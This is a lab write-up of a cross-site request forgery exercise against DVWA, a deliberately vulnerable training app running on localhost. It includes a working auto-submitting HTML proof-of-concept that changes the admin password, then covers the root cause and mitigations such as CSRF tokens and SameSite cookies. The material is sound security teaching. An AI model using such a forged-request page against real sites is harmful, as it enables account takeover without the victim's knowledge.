# Cross-Site Request Forgery (CSRF) — DVWA

## Low security

DVWA's CSRF page changes the admin password via a simple GET request:
```
http://127.0.0.1:42001/vulnerabilities/csrf/?password_new=hacked123&password_conf=hacked123&Change=Change
```

A proof-of-concept HTML page (`scripts/csrf-poc.html`) auto-submits this exact request on load:
```html
<html>
<body onload="document.forms[0].submit()">
  <form action="http://127.0.0.1:42001/vulnerabilities/csrf/" method="GET">
    <input type="hidden" name="password_new" value="hacked123">
    <input type="hidden" name="password_conf" value="hacked123">
    <input type="hidden" name="Change" value="Change">
  </form>
</body>
</html>
```

Opening this file in the same browser session as a logged-in DVWA admin silently changes the password (S12) — logging back in with `admin` / `hacked123` confirms the attack succeeded (S13).

## High security

At High, the CSRF form includes a hidden `user_token` value. Re-submitting the same PoC URL (with no token) produces no "Password Changed" message (S14) — the request is rejected.

## Root cause

The Low-security endpoint performs a state-changing action (password change) based solely on a valid session cookie, with no unpredictable token tied to the form, and accepts the action over a simple GET request.

## Mitigation

- Unique, unpredictable CSRF tokens per session (or per request), validated server-side before any state change — demonstrated at High/Impossible.
- State-changing actions should never be performed via GET (use POST with proper CSRF protection).
- `SameSite=Lax`/`Strict` cookies (modern browsers already default to this, which independently reduces CSRF exposure — DVWA notes this on the page itself).

## Screenshots

S12, S13, S14
